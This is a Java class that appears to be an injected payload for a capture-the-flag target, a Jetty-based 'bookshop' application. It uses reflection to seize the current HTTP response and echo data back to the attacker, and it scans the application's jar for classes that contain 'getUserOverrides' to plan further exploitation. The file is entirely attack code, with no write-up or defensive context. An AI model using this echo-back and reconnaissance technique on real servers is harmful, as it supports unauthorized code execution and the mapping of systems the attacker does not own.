import java.util.zip.*;
import java.nio.file.*;

public class FindMethod {
  static void echo(String s) throws Exception {
    Object c = Class.forName("org.eclipse.jetty.server.HttpConnection").getMethod("getCurrentConnection").invoke(null);
    Object r = c.getClass().getMethod("getHttpChannel").invoke(c);
    r = r.getClass().getMethod("getResponse").invoke(r);
    Object out = r.getClass().getMethod("getOutputStream").invoke(r);
    out.getClass().getMethod("write", byte[].class).invoke(out, (Object)s.getBytes());
    out.getClass().getMethod("flush").invoke(out);
  }
  public static void open() throws Exception {
    StringBuilder sb = new StringBuilder();
    try (ZipFile z = new ZipFile("/opt/bookshop/random.jar")) {
      z.stream().filter(e -> e.getName().endsWith(".class") && !e.getName().startsWith("ctf/")).forEach(e -> {
        try {
          byte[] b = z.getInputStream(e).readAllBytes();
          String s = new String(b, java.nio.charset.StandardCharsets.ISO_8859_1);
          if (s.contains("getUserOverrides")) sb.append(e.getName()).append("\n");
        } catch (Exception ignored) {}
      });
    }
    echo(sb.length() == 0 ? "NONE" : sb.toString());
  }
}
